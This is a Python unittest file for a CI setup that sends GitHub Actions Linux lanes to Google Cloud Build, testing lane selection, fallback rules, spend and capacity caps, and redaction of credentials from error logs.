#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
# SPDX-FileCopyrightText: 2026 Hushh
"""Contracts for the Cloud Build compute mirror (docs/operations/ci/cloud-build-compute-mirror.md).

Covers: expression semantics, lane selection parity with ci.yml, the default
(github) job graph staying unchanged, gate wiring, the backend and adoption
decision tables, idempotency keys, and lane-runner parity with GitHub runners.
"""

from __future__ import annotations

import base64
import datetime as dt
import gzip
import hashlib
import io
import itertools
import json
import os
import re
import subprocess
import sys
import tempfile
import unittest
import urllib.error
import urllib.parse
from contextlib import redirect_stderr, redirect_stdout
from dataclasses import replace
from pathlib import Path
from threading import Barrier
from unittest.mock import Mock, call, patch

sys.path.insert(0, str(Path(__file__).resolve().parent))
import ci_compute_backend as cb  # noqa: E402
import cloudbuild_lane_runner as runner  # noqa: E402
import gha_workflow as gha  # noqa: E402

ROOT = Path(__file__).resolve().parents[2]
WORKFLOW = gha.load_yaml(ROOT / ".github" / "workflows" / "ci.yml")
POLICY = cb.load_policy()
SUFFIX = "needs['preflight-gate'].outputs.compute != 'cloudbuild'"
STATUS = {
    "cancelled": lambda: False,
    "always": lambda: True,
    "success": lambda: True,
    "failure": lambda: False,
}
DEFAULT_MATRIX = '{"shard":["1/3","2/3","3/3"]}'


def preflight(
    frontend="false",
    backend="false",
    android="false",
    document="false",
    database="true",
    ios="false",
) -> dict:
    return {
        "frontend": frontend,
        "backend": backend,
        "android": android,
        "document": document,
        "database": database,
        "ios": ios,
        "editor": "false",
    }


def needs(outputs: dict, matrix: str = DEFAULT_MATRIX) -> dict:
    return {"preflight-gate": {**outputs, "unit_matrix": matrix}}


def job_runs(
    job_id: str,
    outputs: dict,
    compute: str,
    inputs: dict | None = None,
    mirrored_lanes: str | None = None,
) -> bool:
    if mirrored_lanes is None:
        mirrored_lanes = "," + ",".join(POLICY.lanes) + "," if compute == "cloudbuild" else ""
    ctx = {
        "needs": {
            "preflight-gate": {
                "result": "success",
                "outputs": {
                    **outputs,
                    "unit_matrix": DEFAULT_MATRIX,
                    "compute": compute,
                    "mirrored_lanes": mirrored_lanes,
                },
            },
        },
        "inputs": inputs or {},
        "github": {"event_name": "pull_request"},
        "vars": {},
    }
    return gha.truthy(
        gha.evaluate(WORKFLOW["jobs"][job_id].get("if", "success()"), ctx, status=STATUS)
    )


def as_google_returns(body: dict, build_id: str = "0b1d", status: str = "SUCCESS") -> dict:
    """A submitted build as the API reports it: variables filled in, server fields added.

    Matches real hussh-ci-compute builds. Plain string replacement on purpose:
    it must not share code with the check it exercises.
    """
    text = json.dumps(body["steps"]).replace("$$", "\0")
    for name, value in {**body["substitutions"], "BUILD_ID": build_id}.items():
        quoted = json.dumps(value)[1:-1]
        text = text.replace(f"${{{name}}}", quoted).replace(f"${name}/", f"{quoted}/")
        text = text.replace(f"${name}.json", f"{quoted}.json")
    assert not re.search(r"\$\{?_?[A-Z]", text), "a variable was left unfilled"
    server = {"status": status, "timing": {"startTime": "x"}, "pullTiming": {}, "exitCode": 0}
    return {
        **body,
        "id": build_id,
        "status": status,
        "createTime": "2026-12-18T12:00:00Z",
        "steps": [{**step, **server} for step in json.loads(text.replace("\0", "$"))],
        "sourceProvenance": {},
    }


class ExpressionSemantics(unittest.TestCase):
    def ev(self, text, ctx=None):
        return gha.evaluate(text, ctx or {}, status=STATUS)

    def test_logical_operators_return_operand_values(self):
        self.assertEqual(self.ev("'' || 'fallback'"), "fallback")
        self.assertEqual(self.ev("'a' && 'b'"), "b")
        self.assertEqual(self.ev("null && 'b'"), None)

    def test_github_coercion_rules(self):
        ctx = {"inputs": {}}
        self.assertTrue(self.ev("inputs.production_recovery_sha == ''", ctx))
        self.assertTrue(self.ev("'ABC' == 'abc'"))
        self.assertFalse(self.ev("'true' == true"))
        self.assertTrue(self.ev("!cancelled() && 1 == 1.0"))

    def test_functions_and_templates(self):
        ctx = {"github": {"base_ref": "dev"}, "x": '{"shard":["1/1"]}'}
        self.assertEqual(
            self.ev("format('origin/{0}', github.base_ref || 'main')", ctx), "origin/dev"
        )
        self.assertEqual(self.ev("fromJSON(x).shard[0]", ctx), "1/1")
        self.assertEqual(gha.render("a ${{ github.base_ref }} b", ctx), "a dev b")
        with self.assertRaises(gha.ExpressionError):
            self.ev("unknownFunction()")


class LaneSelectionParity(unittest.TestCase):
    def test_policy_lanes_are_exactly_the_linux_lane_jobs(self):
        default_runner_ctx = {
            "needs": {"preflight-gate": {"outputs": {"linux_runner": '"ubuntu-24.04"'}}},
        }
        linux = {
            job_id
            for job_id, job in WORKFLOW["jobs"].items()
            if "preflight-gate" in (job.get("needs") or [])
            and str(gha.render_value(job.get("runs-on", ""), default_runner_ctx)).startswith(
                "ubuntu"
            )
            # iOS Web Export runs on Linux but is the iOS build's own input
            # (an artifact ios-native-check downloads), so iOS keeps it on GitHub.
            and job_id not in ("cloudbuild-lanes", "ci-status", "ios-web-export")
        }
        self.assertEqual(set(POLICY.lanes), linux)
        self.assertNotIn("ios-native-check", POLICY.lanes)
        self.assertNotIn("ios-web-export", POLICY.lanes)

    def test_selection_matches_ci_yml_for_every_selection_combination(self):
        flags = ("true", "false")
        for frontend, backend, android, document, database in itertools.product(flags, repeat=5):
            outputs = preflight(frontend, backend, android, document, database)
            selected = {
                lane.job
                for lane in cb.select_lanes(WORKFLOW, POLICY, needs(outputs), "pull_request")
            }
            for compute in ("", "github", "shadow"):
                expected = {job for job in POLICY.lanes if job_runs(job, outputs, compute)}
                self.assertEqual(selected, expected, (outputs, compute))
            # cloudbuild: no Linux lane runs on GitHub; iOS is untouched.
            self.assertFalse([job for job in POLICY.lanes if job_runs(job, outputs, "cloudbuild")])
            self.assertEqual(
                job_runs("ios-native-check", {**outputs, "ios": "true"}, "cloudbuild"), True
            )

    def test_fixture_table(self):
        frontend = [
            "web-core-check",
            "web-targeted-check",
            "web-full-suite-check@1/3",
            "web-full-suite-check@2/3",
            "web-full-suite-check@3/3",
            "integration-check",
        ]
        backend = [
            "protocol-check",
            "protocol-check-two",
            "protocol-check-three",
            "protocol-database-check",
            "protocol-database-check-two",
            "protocol-database-check-three",
            "protocol-database-check-four",
            "protocol-database-check-five",
            "protocol-database-check-six",
            "protocol-database-check-seven",
            "protocol-database-check-eight",
            "mcp-package-check",
            "integration-check",
        ]
        table = [
            (preflight(frontend="true"), ["repo-governance", *frontend]),
            (preflight(backend="true"), ["repo-governance", *backend]),
            (
                preflight(backend="true", database="false"),
                ["repo-governance", *(lane for lane in backend if "database" not in lane)],
            ),
            (preflight(document="true"), ["repo-governance", "integration-check"]),
            (preflight(android="true"), ["repo-governance", "android-native-check"]),
            (preflight(ios="true"), ["repo-governance"]),
            (preflight(), ["repo-governance"]),
        ]
        for outputs, expected in table:
            lanes = [
                lane.id
                for lane in cb.select_lanes(WORKFLOW, POLICY, needs(outputs), "pull_request")
            ]
            self.assertEqual(sorted(lanes), sorted(expected), outputs)

    def test_unit_matrix_follows_ui_contracts_plan(self):
        lanes = cb.select_lanes(
            WORKFLOW, POLICY, needs(preflight(frontend="true"), '{"shard":["1/1"]}'), "pull_request"
        )
        self.assertIn("web-full-suite-check@1/1", [lane.id for lane in lanes])

    def test_recovery_runs_keep_unsharded_partitions(self):
        lanes = cb.select_lanes(
            WORKFLOW,
            POLICY,
            needs(preflight(backend="true")),
            "pull_request",
            inputs={"production_recovery_sha": "a" * 40},
        )
        self.assertNotIn("protocol-check-two", [lane.job for lane in lanes])


class DefaultGraphUnchanged(unittest.TestCase):
    """With CI_COMPUTE_BACKEND unset the job graph behaves exactly as before."""

    def test_lane_conditions_only_gain_the_offload_conjunct(self):
        for job in POLICY.lanes:
            condition = " ".join(str(WORKFLOW["jobs"][job]["if"]).split())
            bootstrap_suffix = (
                "!(needs['preflight-gate'].outputs.compute == 'cloudbuild' && "
                f"contains(needs['preflight-gate'].outputs.mirrored_lanes, ',{job},'))"
            )
            self.assertTrue(
                condition.endswith("&& " + SUFFIX) or condition.endswith("&& " + bootstrap_suffix),
                job,
            )
            self.assertEqual(condition.count("compute"), 1, job)

    def test_new_mirrored_lanes_bootstrap_on_github_when_base_lacks_them(self):
        outputs = preflight(backend="true")
        new_lanes = (
            "repo-governance",
            "protocol-database-check-five",
            "protocol-database-check-six",
            "protocol-database-check-seven",
            "protocol-database-check-eight",
        )
        # Older base branch (empty or pre-Pack-2A mirrored_lanes): newly added lanes stay
        # on GitHub while existing mirrored lanes offload to Cloud Build.
        pre_pack2a = "," + ",".join(j for j in POLICY.lanes if j != "repo-governance") + ","
        for job in new_lanes:
            self.assertTrue(job_runs(job, outputs, "cloudbuild", mirrored_lanes=""), job)
            self.assertFalse(job_runs(job, outputs, "cloudbuild"), job)
        self.assertTrue(job_runs("repo-governance", outputs, "cloudbuild", mirrored_lanes=pre_pack2a))
        self.assertFalse(
            job_runs("protocol-database-check-five", outputs, "cloudbuild", mirrored_lanes=pre_pack2a)
        )
        self.assertFalse(
            job_runs("protocol-database-check", outputs, "cloudbuild", mirrored_lanes="")
        )

    def test_compute_output_comes_only_from_opt_in_steps(self):
        gate = WORKFLOW["jobs"]["preflight-gate"]
        self.assertEqual(gate["outputs"]["compute"], "${{ steps.compute-plan.outputs.compute }}")
        self.assertEqual(
            gate["outputs"]["mirrored_lanes"],
            "${{ steps.compute-plan.outputs.mirrored_lanes }}",
        )
        planner = [
            s
            for s in gate["steps"]
            if "compute" in str(s.get("id", "")) or "backup compute" in str(s.get("name", ""))
        ]
        self.assertGreaterEqual(len(planner), 5)
        for step in planner:
            condition = str(step.get("if", ""))
            self.assertTrue(
                "vars.CI_COMPUTE_BACKEND" in condition
                or condition == "steps.compute-auth.outcome == 'success'",
                step.get("name"),
            )
            if step.get("id") in ("compute-auth", "compute-sdk", "compute-plan"):
                self.assertTrue(step.get("continue-on-error"), step.get("name"))
        # Unset or github never matches the opt-in condition.
        condition = planner[0]["if"]
        for value in ("", "github", "GITHUB-typo"):
            ctx = {
                "vars": {"CI_COMPUTE_BACKEND": value},
                "github": {"event_name": "pull_request"},
                "inputs": {},
            }
            self.assertFalse(gha.truthy(gha.evaluate(condition, ctx, status=STATUS)), value)

    def test_fork_pull_requests_skip_workload_identity(self):
        condition = next(
            s
            for s in WORKFLOW["jobs"]["preflight-gate"]["steps"]
            if s.get("name") == "Check out backup compute policy"
        )["if"]

        def pr(head_repo):
            return {
                "vars": {"CI_COMPUTE_BACKEND": "cloudbuild"},
                "inputs": {},
                "github": {
                    "event_name": "pull_request",
                    "repository": "hushh-labs/hushh-research",
                    "event": {"pull_request": {"head": {"repo": {"full_name": head_repo}}}},
                },
            }

        self.assertFalse(gha.truthy(gha.evaluate(condition, pr("someone/fork"), status=STATUS)))
        self.assertTrue(
            gha.truthy(gha.evaluate(condition, pr("hushh-labs/hushh-research"), status=STATUS))
        )
        queue = {
            "vars": {"CI_COMPUTE_BACKEND": "cloudbuild"},
            "inputs": {},
            "github": {
                "event_name": "merge_group",
                "repository": "hushh-labs/hushh-research",
                "event": {},
            },
        }
        self.assertTrue(gha.truthy(gha.evaluate(condition, queue, status=STATUS)))

    def test_missing_base_script_falls_back_to_github_compute(self):
        steps = {s["id"]: s for s in WORKFLOW["jobs"]["preflight-gate"]["steps"] if s.get("id")}
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            policy_out = root / "policy.out"
            plan_out = root / "plan.out"
            summary = root / "summary.md"
            env = {
                **os.environ,
                "GITHUB_OUTPUT": str(policy_out),
                "GITHUB_STEP_SUMMARY": str(summary),
            }
            subprocess.run(
                ["bash", "-euo", "pipefail", "-c", steps["compute-policy"]["run"]],
                cwd=root,
                env=env,
                check=True,
                capture_output=True,
                text=True,
            )
            self.assertEqual(policy_out.read_text().strip(), "available=false")

            auth_ctx = {
                "vars": {"CI_COMPUTE_BACKEND": "auto"},
                "inputs": {},
                "github": {
                    "event_name": "pull_request",
                    "repository": "hushh-labs/hushh-research",
                    "event": {
                        "pull_request": {
                            "head": {"repo": {"full_name": "hushh-labs/hushh-research"}}
                        }
                    },
                },
                "steps": {"compute-policy": {"outputs": {"available": "false"}}},
            }
            self.assertFalse(
                gha.truthy(gha.evaluate(steps["compute-auth"]["if"], auth_ctx, status=STATUS))
            )
            auth_ctx["steps"]["compute-policy"]["outputs"]["available"] = "true"
            self.assertTrue(
                gha.truthy(gha.evaluate(steps["compute-auth"]["if"], auth_ctx, status=STATUS))
            )

            env["GITHUB_OUTPUT"] = str(plan_out)
            subprocess.run(
                ["bash", "-euo", "pipefail", "-c", steps["compute-plan"]["run"]],
                cwd=root,
                env=env,
                check=True,
                capture_output=True,
                text=True,
            )
            self.assertEqual(plan_out.read_text().strip(), "compute=github")
            self.assertIn("**github**", summary.read_text())

    def test_coordinator_is_skipped_unless_planned(self):
        job = WORKFLOW["jobs"]["cloudbuild-lanes"]
        for compute, expected in (
            ("", False),
            ("github", False),
            ("cloudbuild", True),
            ("shadow", True),
        ):
            ctx = {
                "needs": {"preflight-gate": {"result": "success", "outputs": {"compute": compute}}}
            }
            self.assertEqual(gha.truthy(gha.evaluate(job["if"], ctx, status=STATUS)), expected)

    def test_gate_substitutes_every_offloaded_lane(self):
        gate = WORKFLOW["jobs"]["ci-status"]
        self.assertIn("cloudbuild-lanes", gate["needs"])
        script = gate["steps"][0]["run"]
        coordinator_outputs = WORKFLOW["jobs"]["cloudbuild-lanes"]["outputs"]
        for job in POLICY.lanes:
            self.assertIn(
                f"needs['cloudbuild-lanes'].outputs['{job}'] || needs['{job}'].result", script
            )
            self.assertEqual(coordinator_outputs[job], f"${{{{ steps.lanes.outputs['{job}'] }}}}")
        self.assertIn("needs['ios-native-check'].result", script)
        self.assertNotIn("cloudbuild-lanes'].outputs['ios-native-check", script)

    def test_reusable_callers_grant_the_requested_permissions(self):
        for name, job in (
            ("queue-validation.yml", "combined-checks"),
            ("validate-production-recovery-source.yml", "functional"),
        ):
            caller = gha.load_yaml(ROOT / ".github" / "workflows" / name)
            self.assertEqual(caller["jobs"][job]["permissions"].get("id-token"), "write", name)
            self.assertEqual(caller["jobs"][job]["permissions"].get("actions"), "read", name)


class BackendDecision(unittest.TestCase):
    def decide(self, mode, **overrides):
        args = dict(
            event="pull_request",
            fork=False,
            exact_source=False,
            lanes_needed=6,
            auth_ok=True,
            ongoing_builds=0,
            queue=cb.QueueStats(0, 0),
            policy=POLICY,
        )
        args.update(overrides)
        return cb.decide_backend(mode, **args).backend

    def test_github_and_unknown_modes_stay_on_github(self):
        for mode in ("", "github", "GitHub", "cloud", None):
            self.assertEqual(self.decide(mode), "github")

    def test_explicit_modes(self):
        self.assertEqual(self.decide("cloudbuild"), "cloudbuild")
        self.assertEqual(self.decide("shadow"), "shadow")

    def test_every_doubt_falls_back_to_github(self):
        for override in (
            dict(event="workflow_dispatch"),
            dict(fork=True),
            dict(exact_source=True),
            dict(lanes_needed=0),
            dict(auth_ok=False),
            dict(ongoing_builds=None),
            dict(ongoing_builds=POLICY.max_ongoing_builds),
        ):
            self.assertEqual(self.decide("cloudbuild", **override), "github", override)
            self.assertEqual(
                self.decide("auto", queue=cb.QueueStats(6, 120, 14), **override), "github", override
            )

    def test_auto_threshold_table(self):
        jobs, seconds = POLICY.queued_jobs_threshold, POLICY.oldest_queued_seconds_threshold
        table = [
            (cb.QueueStats(jobs - 1, seconds - 1), "github"),
            (cb.QueueStats(jobs, 0), "cloudbuild"),
            (cb.QueueStats(1, seconds), "cloudbuild"),
            (cb.QueueStats(1, seconds + 1), "cloudbuild"),
            (cb.QueueStats(0, 0, 6), "github"),
            (cb.QueueStats(1, 0, 6), "github"),
            (cb.QueueStats(0, 0, 7), "github"),
            (cb.QueueStats(0, 0), "github"),
            (None, "github"),
        ]
        for queue, expected in table:
            self.assertEqual(self.decide("auto", queue=queue), expected, queue)

    def test_auto_requires_real_ubuntu_pressure_with_separate_xcode_thresholds(self):
        for ios, jobs, age in [(False, 4, 30), (True, 6, 60)]:
            for n, seconds, expected in [
                (jobs - 1, age - 1, "github"),
                (jobs, 0, "cloudbuild"),
                (1, age, "cloudbuild"),
            ]:
                with self.subTest(ios=ios, jobs=n, seconds=seconds):
                    self.assertEqual(
                        self.decide("auto", xcode_active=ios, queue=cb.QueueStats(n, seconds, 100)),
                        expected,
                    )

    def test_auto_merge_group_requires_observed_queue_pressure(self):
        # Reason: guards queue-aware auto routing for merge_group runs so idle GitHub runners handle merge queues without blind Cloud Build bursts.
        for ios, jobs, age in (
            ("false", POLICY.queued_jobs_threshold, POLICY.oldest_queued_seconds_threshold),
            (
                "true",
                POLICY.xcode_queued_jobs_threshold,
                POLICY.xcode_oldest_queued_seconds_threshold,
            ),
        ):
            for queue, expected in (
                (None, "github"),
                (cb.QueueStats(0, 0, 20), "github"),
                (cb.QueueStats(jobs - 1, age - 1), "github"),
                (cb.QueueStats(jobs, 0), "cloudbuild"),
                (cb.QueueStats(1, age), "cloudbuild"),
            ):
                with (
                    self.subTest(ios=ios, queue=queue),
                    patch.object(cb, "read_queue", return_value=queue) as sample,
                ):
                    output, _ = self.plan(None, ios=ios, GITHUB_EVENT_NAME="merge_group")
                    self.assertIn(f"compute={expected}", output.splitlines())
                    sample.assert_called_once()
        # Negative controls: capacity ceiling, auth failure, and missing inventory fail closed.
        for override in (
            dict(auth_ok=False),
            dict(ongoing_builds=None),
            dict(ongoing_builds=POLICY.max_ongoing_builds - 3, lanes_needed=4),
        ):
            self.assertEqual(
                self.decide("auto", event="merge_group", queue=cb.QueueStats(20, 300), **override),
                "github",
                override,
            )

    def test_several_full_runs_fit_on_cloud_build_together(self):
        # 24 December 2026: 21 ongoing builds sent this 14 lane run back to a full GitHub queue.
        busy = cb.QueueStats(38, 1045, 19)
        for ongoing in (21, 66):
            self.assertEqual(
                self.decide("auto", ongoing_builds=ongoing, lanes_needed=14, queue=busy),
                "cloudbuild",
            )

    def test_build_ceiling_stays_inside_private_pool_quota(self):
        # hussh-ci-compute, us-central1: 2,400 concurrent private pool CPUs.
        # 96 * 8 = 768 CPUs (32% of 2,400), keeping >= 25% headroom for concurrent builds.
        cpus = int(POLICY.raw["worker_pool_machine_type"].rsplit("-", 1)[1])
        self.assertTrue(POLICY.worker_pool)
        self.assertLessEqual(POLICY.max_ongoing_builds * cpus, 2400)
        self.assertLessEqual(POLICY.max_ongoing_builds * cpus, int(2400 * 0.75))

    def test_queue_stats_count_active_ubuntu_jobs_and_only_age_queued_jobs(self):
        now = dt.datetime(2026, 12, 18, 12, 0, tzinfo=dt.timezone.utc)
        jobs = [
            {"status": "queued", "labels": ["ubuntu-24.04"], "created_at": "2026-12-18T11:50:00Z"},
            {"status": "queued", "labels": ["xcode-27"], "created_at": "2026-12-18T11:00:00Z"},
            {
                "status": "in_progress",
                "labels": ["linux", "ubuntu-24.04", "ubuntu"],
                "created_at": "2026-12-18T11:00:00Z",
            },
        ]
        jobs.extend(
            [
                {"status": "in_progress", "labels": ["macos-15"]},
                {"status": "completed", "labels": ["ubuntu-latest"]},
            ]
        )
        self.assertEqual(cb.queue_stats(jobs, "ubuntu", now), cb.QueueStats(1, 600.0, 1))

    def test_queue_parallel_reads_deduplicate_transitioning_runs_and_obey_cap(self):
        pair = Barrier(2, timeout=5)

        def get(path, token):
            pair.wait()  # Both status requests, then both job requests must overlap.
            if "status=queued" in path:
                return {"workflow_runs": [{"id": 1}]}
            if "status=in_progress" in path:
                return {"workflow_runs": [{"id": 1}, {"id": 2}, {"id": 3}]}
            count = int(path.split("/runs/")[1].split("/")[0])
            return {"jobs": [{"status": "in_progress", "labels": ["ubuntu-latest"]}] * count}

        with patch.object(cb, "github_get", side_effect=get) as api:
            stats = cb.read_queue("owner/repo", "", replace(POLICY, max_runs_inspected=2))
        self.assertEqual(api.call_count, 4)
        self.assertEqual(stats, cb.QueueStats(0, 0, 3))

    def plan(self, get, *, inventory=None, cost=0, ios="false", **overrides):
        # Select real frontend, backend (without DB) and Android lanes including the matrix.
        outputs = preflight(
            frontend="true", backend="true", database="false", android="true", ios=ios
        )
        with tempfile.TemporaryDirectory() as tmp:
            event = Path(tmp) / "event"
            event.write_text("{}")
            output = Path(tmp) / "output"
            env = {
                "GITHUB_EVENT_NAME": "pull_request",
                "GITHUB_EVENT_PATH": str(event),
                "GITHUB_REPOSITORY": POLICY.repository,
                "GITHUB_OUTPUT": str(output),
                "GITHUB_SHA": "a" * 40,
                "CI_COMPUTE_NEEDS_JSON": json.dumps(
                    {job: {"outputs": data} for job, data in needs(outputs).items()}
                ),
                "CI_COMPUTE_BACKEND": "auto",
                "CI_COMPUTE_AUTH_OUTCOME": "success",
                **overrides,
            }
            with (
                patch.dict(os.environ, env, clear=True),
                patch.object(cb, "gcloud_token", return_value=""),
                patch.object(cb.CloudBuildApi, "_call", return_value=inventory or {}) as cloud,
                patch.object(cb.cloudbuild_spend, "snapshot", return_value={"estimated_usd": cost}),
                patch.object(cb, "github_get", side_effect=get),
                redirect_stdout(io.StringIO()) as log,
            ):
                self.assertEqual(cb.cmd_plan(None), 0)
            if inventory is not None:
                query = urllib.parse.urlsplit(cloud.call_args.args[1]).query
                filters = urllib.parse.parse_qs(query)["filter"][0].split(" OR ")
                self.assertCountEqual(
                    filters, ['status="PENDING"', 'status="QUEUED"', 'status="WORKING"']
                )
            return output.read_text().strip(), log.getvalue().strip()

    def test_primary_admits_the_whole_matrix_or_keeps_it_on_github(self):
        for cap in (24, 30, 96):
            policy = replace(POLICY, max_ongoing_builds=cap)
            for extra, expected in ((0, "cloudbuild"), (1, "github")):
                with (
                    self.subTest(cap=cap, extra=extra),
                    patch.object(cb, "load_policy", return_value=policy),
                ):
                    # The fixture selects 12 lanes after expanding shards (including repo-governance).
                    builds = [{"status": "WORKING"}] * (cap - 12)
                    if extra:
                        builds.append({"status": "PENDING"})
                    output, _ = self.plan(
                        None, inventory={"builds": builds}, CI_COMPUTE_BACKEND="cloudbuild"
                    )
                    lines = output.splitlines()
                    self.assertIn(f"compute={expected}", lines)
                    if expected == "cloudbuild":
                        self.assertIn(
                            "mirrored_lanes=," + ",".join(policy.lanes) + ",",
                            lines,
                        )
                    else:
                        self.assertEqual(lines, ["compute=github"])

    def test_primary_rejects_incomplete_active_inventory(self):
        for page in ({"builds": [], "nextPageToken": "more"}, {"builds": {}}):
            with self.subTest(page=page):
                output, log = self.plan(None, inventory=page, CI_COMPUTE_BACKEND="cloudbuild")
                self.assertEqual(output, "compute=github")
                self.assertIn("inventory unavailable", log)

    def test_auto_keeps_github_until_jobs_actually_queue(self):
        def get(path, token):
            if "status=" in path:
                return {"workflow_runs": [] if "status=queued" in path else [{"id": 1}]}
            return {"jobs": [{"status": "in_progress", "labels": ["ubuntu-24.04"]}] * 14}

        output, log = self.plan(get)
        self.assertEqual(output, "compute=github")
        self.assertEqual(log, "in_progress=14 queued=0 planned=12 oldest=0s -> compute=github")

    def test_preflight_xcode_and_cost_controls(self):
        self.assertEqual(POLICY.daily_spend_cap_usd, 350.0)
        self.assertEqual(POLICY.raw["dependency_cache_bucket"], "hussh-ci-dependency-cache")
        self.assertEqual(
            POLICY.raw["cache_seeder_service_account"],
            "hussh-ci-cache-seeder@hussh-ci-compute.iam.gserviceaccount.com",
        )
        with patch.object(cb, "read_queue", return_value=cb.QueueStats(4, 31)):
            self.assertEqual(self.plan(None, ios="true")[0], "compute=github")
            self.assertIn(
                "compute=cloudbuild", self.plan(None, ios="false", cost=349.99)[0].splitlines()
            )
            self.assertIn(
                "mirrored_lanes=," + ",".join(POLICY.lanes) + ",",
                self.plan(None, ios="false", cost=349.99)[0].splitlines(),
            )
            for mode in ("cloudbuild", "shadow", "auto"):
                for cost, reason in [
                    (350.0, "daily_spend_cap_exceeded"),
                    (351, "daily_spend_cap_exceeded"),
                    (None, "daily_spend_unavailable"),
                ]:
                    with self.subTest(mode=mode, cost=cost), tempfile.TemporaryDirectory() as tmp:
                        path = Path(tmp) / "cloudbuild-telemetry.json"
                        summary = Path(tmp) / "summary"
                        output, _ = self.plan(
                            None,
                            cost=cost,
                            CI_COMPUTE_BACKEND=mode,
                            CI_COMPUTE_TELEMETRY_FILE=str(path),
                            GITHUB_STEP_SUMMARY=str(summary),
                        )
                        self.assertIn("compute=github", output.splitlines())
                        self.assertIn("admission_report=true", output.splitlines())
                        self.assertEqual(json.loads(path.read_text())["fallback_reason"], reason)
                        self.assertIn("fallback_reason: " + reason, summary.read_text())
        with patch.object(cb, "read_queue", return_value=cb.QueueStats(6, 61)):
            self.assertIn(
                "compute=cloudbuild", self.plan(None, ios="true", cost=349.99)[0].splitlines()
            )
        # A busy merge queue is still subject to the same rolling spend cap.
        with patch.object(cb, "read_queue", return_value=cb.QueueStats(20, 300)):
            self.assertIn(
                "compute=cloudbuild",
                self.plan(None, GITHUB_EVENT_NAME="merge_group", cost=349.99)[0].splitlines(),
            )
            self.assertEqual(
                self.plan(None, GITHUB_EVENT_NAME="merge_group", cost=350.0)[0],
                "compute=github",
            )
            self.assertEqual(
                self.plan(None, GITHUB_EVENT_NAME="merge_group", cost=None)[0],
                "compute=github",
            )

    def test_auto_does_not_probe_queue_when_offload_is_forbidden(self):
        for override in (
            {"CI_COMPUTE_AUTH_OUTCOME": "failure"},
            {"CI_COMPUTE_EXACT_SOURCE": "a" * 40},
            {"GITHUB_EVENT_NAME": "workflow_dispatch"},
        ):
            with self.subTest(override=override):
                calls = []
                output, log = self.plan(lambda *args: calls.append(args), **override)
                self.assertEqual(output, "compute=github")
                self.assertNotIn("planner error", log)
                self.assertEqual(calls, [])

    def test_facts_that_cannot_be_sent_keep_the_run_on_github(self):
        with patch.object(cb, "facts_substitutions", side_effect=ValueError("too large")):
            output, log = self.plan(lambda path, token: {"workflow_runs": []})
        self.assertEqual(output, "compute=github")
        self.assertIn("planner error: ValueError: too large", log)

    def test_failed_or_malformed_job_page_does_not_offload_partial_inventory(self):
        def get(path, token):
            if "status=" in path:
                return {"workflow_runs": [{"id": 1}, {"id": 2}]}
            if "/runs/1/" in path:
                return {"jobs": [{"status": "in_progress", "labels": ["ubuntu-24.04"]}] * 14}
            if bad_page is None:
                raise TimeoutError
            return bad_page

        for bad_page in (None, {}, {"jobs": {}}):
            with self.subTest(page=bad_page):
                output, log = self.plan(get)
                self.assertEqual(output, "compute=github")
                self.assertIn("planner error", log)
                self.assertNotIn("in_progress=", log)


class CloudBuildApiErrors(unittest.TestCase):
    def failure(self, body):
        error = urllib.error.HTTPError(
            "https://example.invalid", 403, "Forbidden", {}, io.BytesIO(body)
        )
        opener = Mock(side_effect=error)
        token = Mock(return_value="caller-token")
        api = cb.CloudBuildApi("project", "region", token, opener)
        with (
            redirect_stderr(io.StringIO()) as log,
            self.assertRaises(urllib.error.HTTPError) as caught,
        ):
            api.create({"sensitive": "request-payload"})
        self.assertIs(caught.exception, error)
        token.assert_called_once_with()
        opener.assert_called_once()
        self.assertNotIn("request-payload", log.getvalue())
        return log.getvalue()

    def test_google_diagnostic_is_one_line_and_does_not_echo_credentials(self):
        detail = {
            "status": "PERMISSION_DENIED",
            "message": "Missing\r\ncloudbuild.workerpools.use for caller-token",
            "details": [{"secret": "untrusted"}],
        }
        log = self.failure(json.dumps({"error": detail}).encode())
        self.assertEqual(
            log,
            "Cloud Build POST HTTP 403: PERMISSION_DENIED Missing cloudbuild.workerpools.use for [redacted]\n",
        )

    def test_untrusted_responses_are_bounded_and_preserve_the_original_failure(self):
        for body in (
            b'{"error":{"message":"Bearer private-value"}}',
            b'{"error":{"message":"https://example.invalid/?key=private-value"}}',
            b'{"error":{"message":"private-value' + b"x" * 20000 + b'"}}',
            b"<html>private-value</html>",
            b'{"error":["private-value"]}',
            b"",
        ):
            with self.subTest(length=len(body)):
                log = self.failure(body)
                self.assertNotIn("private-value", log)
                self.assertIn("HTTP 403", log)
                self.assertLess(len(log), 600)


class BaseImage(unittest.TestCase):
    def test_build_exports_the_same_regional_image_and_checks_the_runner_environment(self):
        build = gha.load_yaml(ROOT / "deploy/ci-base-image.cloudbuild.yaml")
        image = f"{POLICY.region}-docker.pkg.dev/{POLICY.project}/ci/ci-base:$BUILD_ID"
        self.assertEqual(build["images"], [image])
        args = build["steps"][0]["args"]
        self.assertEqual(args[args.index("-t") + 1], image)
        dockerfile = (ROOT / "deploy" / args[args.index("-f") + 1]).read_text()
        self.assertIn(
            "FROM ghcr.io/astral-sh/uv:" + POLICY.raw["toolchain"]["uv_bootstrap_version"],
            dockerfile,
        )
        self.assertRegex(
            dockerfile,
            r"(?s)USER runner\n.*RUN bash /usr/local/bin/ci-bootstrap --verify\nUSER root",
        )
        self.assertTrue(
            POLICY.lane_image == "mirror.gcr.io/library/ubuntu:24.04"
            or re.fullmatch(
                re.escape(image.split(":")[0]) + r"@sha256:[a-f0-9]{64}", POLICY.lane_image
            )
        )

    def test_verified_base_skips_install_and_stale_or_missing_base_falls_back(self):
        # Exercise the real branch without running a single privileged command.
        script = (ROOT / "scripts/ci/cloudbuild-lane-bootstrap.sh").read_text()
        branch = script[
            script.index("if [[ -f /etc/ci-base-packages") : script.index("git config --system")
        ]
        body = branch.replace("/etc/ci-base-packages", "manifest").replace("/home/runner", "runner")
        for present, result, installs in ((False, 0, True), (True, 1, True), (True, 0, False)):
            with self.subTest(present=present, verify=result), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                if present:
                    (root / "manifest").touch()
                cache = root / "runner/hostedtoolcache"
                cache.mkdir(parents=True)
                probe = (
                    "set -eu\n"
                    'sudo() { [[ $* == *" --verify" ]] || exit 2; return "$VERIFY"; }\n'
                    "install_base() { echo INSTALL; }\n"
                )
                log = subprocess.check_output(
                    ["bash", "-c", probe + body],
                    cwd=root,
                    text=True,
                    env=dict(os.environ, VERIFY=str(result)),
                )
                self.assertEqual("INSTALL" in log, installs)
